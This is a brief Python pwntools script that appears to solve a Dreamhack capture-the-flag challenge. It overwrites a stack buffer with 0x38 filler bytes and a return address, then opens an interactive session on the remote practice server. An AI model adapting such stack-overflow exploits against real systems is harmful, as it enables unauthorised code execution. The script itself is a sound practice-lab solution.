from pwn import *

context.log_level = "debug"

p = remote("host8.dreamhack.games", 22764)

payload = b"A" * 0x38 + p64(0x4006aa)
p.sendlineafter(b': ', payload)

p.interactive()
